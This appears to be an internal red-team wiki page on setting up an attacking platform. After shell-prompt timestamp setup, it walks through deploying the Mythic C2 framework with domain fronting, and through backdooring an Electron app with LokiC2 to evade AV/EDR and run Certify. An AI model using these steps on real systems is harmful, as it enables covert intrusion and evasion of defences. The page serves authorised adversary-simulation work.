# First Time Setup: Attacking Platform

# Table of Contents

- [Overview](#FirstTimeSetup:AttackingPlatform-Overview)
- [Setup](#FirstTimeSetup:AttackingPlatform-Setup)
  - [Setup NTP synchronization](#FirstTimeSetup:AttackingPlatform-SetupNTPsynchronization)
  - [Time and date stamp setup in prompts](#FirstTimeSetup:AttackingPlatform-Timeanddatestampsetupinprompts)
- [Setup C2 Framework](#FirstTimeSetup:AttackingPlatform-SetupC2Framework)
  - [Mythic](#FirstTimeSetup:AttackingPlatform-Mythic)
  - [Loki](#FirstTimeSetup:AttackingPlatform-Loki)
  - [Cobalt Strike (Deprecated)](#FirstTimeSetup:AttackingPlatform-CobaltStrike(Deprecated))
- [Resources](#FirstTimeSetup:AttackingPlatform-Resources)

# Overview

TL;DR

- You must apply this minimum ask setup on each system you plan to feature in screenshots
- Sync your system time with an internet internet NTP server,
- Add the timestamp marco to your terminal prompt in your .zshrc (or if you're old, your .bashrc) file   
  *(Windows power users you please provide how you do a similar thing for PowerShell)*
- Change your hostname from to mirror the customer's naming convention *(definitely **do not use** Kali)*

There are some very key things that we (in our role as the red team) need to have in place, this page captures everything you need to do on setting up.

# Setup

## Setup NTP synchronization

```
sudo apt update
sudo apt install systemd-timesyncd -y
sudo reboot now
```

```
sudo systemctl enable systemd-timesyncd
sudo systemctl start systemd-timesyncd
timedatectl status
```

## Time and date stamp setup in prompts

### **zsh:**

Set the .zshrc for both your non-root and root account to ensure timestamps are display at all times.

Expand to see what this will look like...

![](14e1f02dde6ff8f26c4414d98f0e9886f7ee4eac6893ad5fa3f8480fe8b10248)

![](29b66b960f500b288511fc08689aa3ae08d70513558b67c4712da060a34da5fa)

```
configure_prompt() {
    prompt_symbol=㉿
    [ "$EUID" -eq 0 ] && prompt_symbol=💀
    case "$PROMPT_ALTERNATIVE" in
        twoline)
            PROMPT=$'%F{%(#.blue.green)}┌──${%* debian_chroot:+($debian_chroot)─}${VIRTUAL_ENV:+($(basename $VIRTUAL_ENV))─}(%B%F{%(#.red.blue)}%n'$prompt_symbol$'%m%b%F{%(#.blue.green)})-[%D{%d/%m/%Y %H:%M:%S}]-[%B%F{reset}%(6~.%-1~/…/%4~.%5~)%b%F{%(#.blue.green)}]\n└─%B%(#.%F{red}#.%F{blue}$)%b%F{reset} '
            ;;
        oneline)
            PROMPT=$'${%* debian_chroot:+($debian_chroot)}${VIRTUAL_ENV:+($(basename $VIRTUAL_ENV))}%B%F{%(#.red.blue)}%n@%m%b%F{reset}:%B%F{%(#.blue.green)}-[%D{%d/%m/%Y %H:%M:%S}]-%~%b%F{reset}%(#.#.$) '
            RPROMPT=
            ;;
        backtrack)
            PROMPT=$'${%* debian_chroot:+($debian_chroot)}${VIRTUAL_ENV:+($(basename $VIRTUAL_ENV))}%B%F{red}%n@%m%b%F{reset}:%B%F{blue}-[%D{%d/%m/%Y %H:%M:%S}]-%~%b%F{reset}%(#.#.$) '
            RPROMPT=
            ;;
    esac
    unset prompt_symbol
}
```

### **bash:**

If using bash instead of zsh, update the .bashrc for root and non-root accounts as follows to achieve the same effect:

```
# START KALI CONFIG VARIABLES
PROMPT_ALTERNATIVE=twoline
NEWLINE_BEFORE_PROMPT=yes
# STOP KALI CONFIG VARIABLES

if [ "$color_prompt" = yes ]; then
    # override default virtualenv indicator in prompt
    VIRTUAL_ENV_DISABLE_PROMPT=1

    prompt_color='\[\033[;32m\]'
    info_color='\[\033[1;34m\]'
    prompt_symbol=㉿
    if [ "$EUID" -eq 0 ]; then # Change prompt colors for root user
        prompt_color='\[\033[;94m\]'
        info_color='\[\033[1;31m\]'
        # Skull emoji for root terminal
        prompt_symbol=💀
    fi  
    case "$PROMPT_ALTERNATIVE" in
        twoline)
            PS1=$prompt_color'┌──${debian_chroot:+($debian_chroot)──}${VIRTUAL_ENV:+(\[\033[0;1m\]$(basename $VIRTUAL_ENV)'$prompt_color')}('$info_color'\u'$prompt_symbol'\h'$prompt_color')-[\t]-[\[\033[0;1m\]\w'$prompt_color']\n'$prompt_color'└─'$info_color'\$\[\033[0m\] ';;
        oneline)
            PS1='${VIRTUAL_ENV:+($(basename $VIRTUAL_ENV)) }${debian_chroot:+($debian_chroot)}'$info_color'\u@\h\[\033[00m\]:'$prompt_color'\[\033[01m\]\w\[\033[00m\]\$ ';;
    esac
    unset prompt_color
    unset info_color
    unset prompt_symbol
else
    PS1='${debian_chroot:+($debian_chroot)}\u@\h:\w\$ '
fi
unset color_prompt force_color_prompt

```

### **very simple bash:**

All of that too complicated, add this to the end of your .bashrc of your user + root user:

```
#Add date and time to commands
export PROMPT_COMMAND="echo -n \[\$(date +%d-%m-%y_%H:%M:%S)\]\ "
```

**Command Prompt:**

Add a date & timestamp to the `cmd.exe` prompt temporarily using the following command:

```
prompt $d $t $p$g
```

![](50f1a69b998c79c347818ee2f873e3ce0df8c3c60ee593ba4860ccbcf38d41e0)

Make the prompt persistant for this user using the `setx` command, e.g:

```
setx PROMPT "$d $t $p$g"
```

For additional formatting options, see <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/prompt>

**PowerShell:**

Add a timestamp to the PowerShell prompt temporarily using the following command:

```
function prompt {"PS $(Get-Date -UFormat '%T') $($executionContext.SessionState.Path.CurrentLocation)$('>' * ($nestedPromptLevel + 1)) ";}
```

![](a136d6ef20db6cf21ec731814d70452041ffc170584686d7d0d64a408cfb5876)

Make the prompt persistant for all users by adding this command to the Profile.ps1 script located at C:\Windows\System32\WindowsPowerShell\v1.0 (may need to create the script if it doesn't already exist). Will also need to allow script execution on the host using the Set-ExecutionPolicy cmdlet to allow the contents of Profile.ps1 to execute on startup.

For additional information on formatting PowerShell prompts, see <https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_prompts?view=powershell-7.5>

# Setup C2 Framework

A decision has been made to be Mythic 1st shop, which means the playbooks within our predefined test cases will be written to be intended be run from this platform.

Our fallback framework will be **[Cobalt Strike](/display/STA/Cobalt+Strike)**. Consultants are free to use whatever [Command and Control (C2)](/pages/viewpage.action?pageId=42435136) framework that they would like, as long as they can achieve the same level of intent as the playbook requires.

For more information, see the **[Purple Team Tooling and Guides](/display/STA/Purple+Team+Tooling+and+Guides)** article.

## Mythic

Learnings

Hack the Box (HTB) as a free pro lab called **[mythical](https://app.hackthebox.com/prolabs/overview/mythical)** which provides a softlanding for learning how to drive the framework.

Mythic is a modularised **[Command and Control (C2)](/pages/viewpage.action?pageId=42435136)** framework that runs the various services in individual docker containers.

- Beacons are called agents
- The agent to server communication is defined by the selected C2 profile
- The httpx C2 profile introduces a malleable-like profile capability to the framework

Recommended Containers

```
# Until pull request 164 is merged into main branch.
sudo ./mythic-cli install github https://github.com/Flangvik/Apollo -f

sudo ./mythic-cli install github https://github.com/MythicC2Profiles/httpx

sudo ./mythic-cli install github https://github.com/MythicC2Profiles/smb

sudo ./mythic-cli install github https://github.com/MythicAgents/forge

sudo ./mythic-cli install github https://github.com/MythicAgents/scarecrow_Wrapper
```

### Deployment Guide

OPSEC Note

This guide includes steps to restrict access to the mythic web interface for specified IP addresses - please action otherwise [security@cybercx.com.au](mailto:security@cybercx.com.au) will eventually be notified when the web interface is picked up by a 3rd-party security vendor.

We will be using SSH local forwarding to access the Mythic web interface from our attacking machine

The agent containers are listening on all interfaces for the inbound connection.

We use domain fronting to obfuscate our C2 infrastructure, reach out to [Matt Stiles](/display/~mstiles@cybercx.com) for assistance.

#### Framework Installation

1. Deploy a kali DYO box using the **[Deploy Your Own (Cloud) Remote Infrastructure](/display/STA/Deploy+Your+Own+%28Cloud%29+Remote+Infrastructure)** form
2. Download the repository onto the deployed server and build the server  

   ```
   sudo git clone https://github.com/its-a-feature/Mythic --depth 1
   sudo apt update; sudo ./install_docker_kali.sh
   sudo apt install git make docker.io docker-compose
   cd /opt/Mythic
   sudo make
   sudo ln -s $(pwd)/mythic-cli /usr/local/bin/mythic-cli
   ```
3. Generate the mythic `.env` file  

   ```
   sudo mythic-cli test
   ```
4. **(OPSEC Action)** Modify the `ALLOWED\_IP\_BLOCKS` in the `.env` file.
   - Remove the currrent values,
   - Add the IP address ranges of your local docker0 and docker bridge interfaces
5. Start the containers  

   ```
   sudo mythic-cli start
   ```
6. Grab the password for the `mythic_admin` user from the `.env` file.
7. Re-connect to the Mythic server using SSH local port forwarding  

   ```
   ssh -l [USERNAME] [IP ADDRESS] -p [PORT] -i [PATH/TO/SSH/KEY] -L 7443:127.0.0.1:7443 -o ServerAliveInterval=60
   ```
8. Install the recommended containers  

   ```
   # Until pull request 164 is merged into main branch.
   sudo ./mythic-cli install github https://github.com/Flangvik/Apollo -f
   
   # Egress C2 Profile
   sudo ./mythic-cli install github https://github.com/MythicC2Profiles/httpx
   
   # P2P C2 Profile
   sudo ./mythic-cli install github https://github.com/MythicC2Profiles/smb
   
   # Brings the sliver armory to mythic
   sudo ./mythic-cli install github https://github.com/MythicAgents/forge
   
   sudo ./mythic-cli install github https://github.com/MythicAgents/scarecrow_Wrapper
   ```
9. Log into the Mythic web interface <https://127.0.0.1:7443>

#### Domain Fronting Setup

This part of the guide assumes you either have access to a CDX tenant, or CCX1 access. If you don't have either, reach out to [Matt Stiles](/display/~mstiles@cybercx.com) for assistance.

- Azure Front Door for https://<your-frontdoor-name>.[azurefd.net](http://azurefd.net)
- Azure Function App for https://<your-app-name>.azurewebsites.net/

##### ApolloGate

1. Create a new resource group, then
2. Create a python function application
   - Flex Consumption
   - 512MB instance memory
3. Once provisioned, click on the deployment center in the left pane
4. Download the **[ApolloGate](/display/STA/ApolloGate)** repository from Bitbucket: <https://bitbucket.cybercx.com.au/projects/PTPRIV/repos/apollogate/browse>
5. Edit the following lines in the `ApolloGate/ApolloGate/__init__.py` file
   - \_BACKEND\_URL to point to your Mythic Server (use HTTP:// INSTEAD of HTTPS://)
   - \_REDIRECT\_URL to point to your decoy website
6. Pack the function app using `func pack .` from within the repository's root directory
7. Select manual deployment and upload the packaged zip file

#### Generate an Agent using the HTTPX profile

The final step is test that everything is plumbed together correctly - this will be done using the HTTPX C2 profile paired with the Apollo agent.

1. Download a malleable HTTPX profile from <https://github.com/Flangvik/Apollo/tree/master/malleable-profile-examples>
2. Remove lines relating to `Referer` or `Origin` headers.
3. Go through the tradition Mythic payload generation workflow, when you get to the `Select C2 Profiles` step
   - Upload the edited malleable profile as the `raw_c2_config` attribute
   - Edit the `callback_domains` attribute, it should be your Azure Function App URL using HTTPS

#### Reference

- <https://www.youtube.com/watch?v=gAovwvd1QSY>
- <https://mythicmeta.github.io/overview/agent_matrix.html>

## Loki

LokiC2 a Node.JS-based stage-1 **[Command and Control (C2)](/pages/viewpage.action?pageId=42435136)** framework, written to built to script-jack vulnerable Electron apps and communicate using Azure Storage Accounts. There are several ways the script-jacking can be performed:

- Backdoor Electron app: leaves the application is a useable state
- Hollow Electron app: intentionally replaces the core of the electron application, breaking it's intended use

### Resources:

- <https://www.youtube.com/watch?v=FYok3diZY78>
- <https://www.youtube.com/watch?v=c8DgrpwJWw0>
- <https://www.ibm.com/think/x-force/bypassing-windows-defender-application-control-loki-c2>

### Setup:

To get this setup, navigate to Microsoft Azure to create a storage account: <https://portal.azure.com/#create/Microsoft.StorageAccount>

![](82e3e5490619fe04fac38207b166cfdf8e15e3b48172f2642bd286dfee5e294b)

Navigate to the **storage account** > **Security + networking** > **Shared access signature**

![](9adc45bb4160a70a78fe32ddaabe4deaaab41442ea456fa2f409561cd0929502)

Ensure the following sections have the below configuration:

- Allowed services should have `blob`, `queue` and `table` checked
- Allowed resource types should have `Service`, `Container` and `Object` checked

Configure the start and end date if you wish to have the storage account expire after a certain date.

Once configured, press the `Generate SAS and connection string` button and note down the values.

![](9ccc8c8bedd7004d3bcc4fe2cb4dda9eea969af6db79d13e3b592d5c3b61703b)

On a Linux (in my case Kali Linux) host, run the following commands.

```
git clone https://github.com/boku7/Loki.git
cd Loki
npm install --save-dev javascript-obfuscator
node create_agent_payload.js
```

Format

The storage account format is `[account].[blob.core.windows.net](http://blob.core.windows.net)`.

Ensure the SAS and connection string output from above is inputted.

![](2c75f4376537ba36fda81f32a7a84ce9aec8d71c3749c57533076ac409fcde33)

Navigate to /app and zip everything inside.

```
cd /app
zip -er loki.zip .
```

![](f78d33f40653c9c13d78b67e174012c1bd3166772e27e04964ab9c6bfc0ee17b)

Transfer /app to the target machine. The /app directory includes:

![](48e5693a68310fdbbbb92f375e34c189d352687f584a644d0ff0331438d66e61)

Download: <https://github.com/boku7/Loki/releases/download/v1/Loki.C2.Client-1.0.0-win.zip> & execute the `Loki C2 client` on Windows.

![](bc3ad7b7931cdc02bc6b08dbd9574d5f01bdde098969ef2029377e002ed87b9d)

Go to View > Configuration and fill out the three input fields with the data obtained after you ran create\_agent\_payload.js.

![](68ff6b4a2d308ee23008ffde7004ee11fe8955c2ad77d583855626ced2c95d47)

Format

The storage account format is `[account].[blob.core.windows.net](http://blob.core.windows.net)`.

Install VSCode: [https://code.visualstudio.com](https://code.visualstudio.com/) or the specific Electron app you and trying to backdoor and navigate to the relevant directory.

(`C:\Users\<username>\AppData\Local\Programs\<app>`)

![](9936c24b491665b5d0956239fb329d34b94c8446f6d979628467d56457c3ab68)

Delete the `/app` directory, in my case, it’s in the below directory:

(`C:\Users\<username>\AppData\Local\Programs\Microsoft VS Code\Resources\app`)

*Your mileage may vary*

*![](29d582d11b1a7acc26fa97723516fe1ccd9dac1b076af8b66c0ed9c638ddd202)*

Transfer the content of the `loki.zip` files onto the client host. E.g.

*![](bf4763d496687451b1401655a2ae66f821552d0ea4d95ed1c2c5f4495d5fe3ec)*

Place it within the relevant directory for your Electron application, for me it was within `/app` .

![](185cefc3469dfc7e40d6dcd4f51d6df2354af43a2741fbaa4ff0a07df0831e7b)

Execute your Electron application, for me it’s Code.exe and see if it can get past AV/EDR/Application Control.

![](0651cfc4092f9117bcd9c6235218ad758d00b3690afc0fc12e34f4be20a2f0fe)

Move back to the client on the Windows host, and see if you get an agent!

![](220668dd25716687b5d85c314cb7a14779815f93175ee91186d8ed7f6fcd9c3a)

### Execute a .NET assembly with Loki

Within a Loki agent we can execute binaries with the below command.

```
assembly C:\Users\hackerman\Certify.exe
```

Loki will then turn it into an ID such as `sc135f6bceb2`.

![](18e513a14281f9c15302185cf736e579df1706f9d559dbd011b6293afdbb7b8e)

 We can then run the following command to obtain Certify execution.

```
assembly <id> find /vulnerable /domain:<fqdn> /ldapserver:<ldap_server>
```

![](61d9dee144ccf4f10b56c9aec178eaf525b328f04ac84cda3a063921d39a5a50)

```

```

Enjoy!

## Cobalt Strike (Deprecated)

See **[Cobalt Strike](/display/STA/Cobalt+Strike)** page.

# Resources

- [NSW TechTalks - Presentation Session - December 2025 - Heist like a threat actor.mp4](https://mxwservices-my.sharepoint.com/:v:/r/personal/mstiles_cybercx_com/Documents/Recordings/STA%20TechTalks%20-%20NSW/NSW%20TechTalks%20-%20Presentation%20Session%20-%20%20December%202025%20-%20Heist%20like%20a%20threat%20actor.mp4?csf=1&web=1&e=n0eWNZ&nav=eyJyZWZlcnJhbEluZm8iOnsicmVmZXJyYWxBcHAiOiJTdHJlYW1XZWJBcHAiLCJyZWZlcnJhbFZpZXciOiJTaGFyZURpYWxvZy1MaW5rIiwicmVmZXJyYWxBcHBQbGF0Zm9ybSI6IldlYiIsInJlZmVycmFsTW9kZSI6InZpZXcifX0%3D)